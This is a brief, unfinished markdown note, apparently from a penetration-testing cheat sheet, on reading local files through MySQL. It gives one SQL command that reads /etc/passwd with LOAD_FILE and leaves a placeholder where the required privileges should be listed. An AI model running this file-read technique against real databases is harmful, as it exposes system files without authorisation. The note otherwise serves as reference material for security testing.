
# Permissions & Conditions
By default a `MySQL` installation does not allow arbitrary file read, but if the correct settings are in place and with the appropriate privileges then you can.

LIST PRIVILEGES HERE.

# Read Local Files
```shell-session
select LOAD_FILE("/etc/passwd");
```
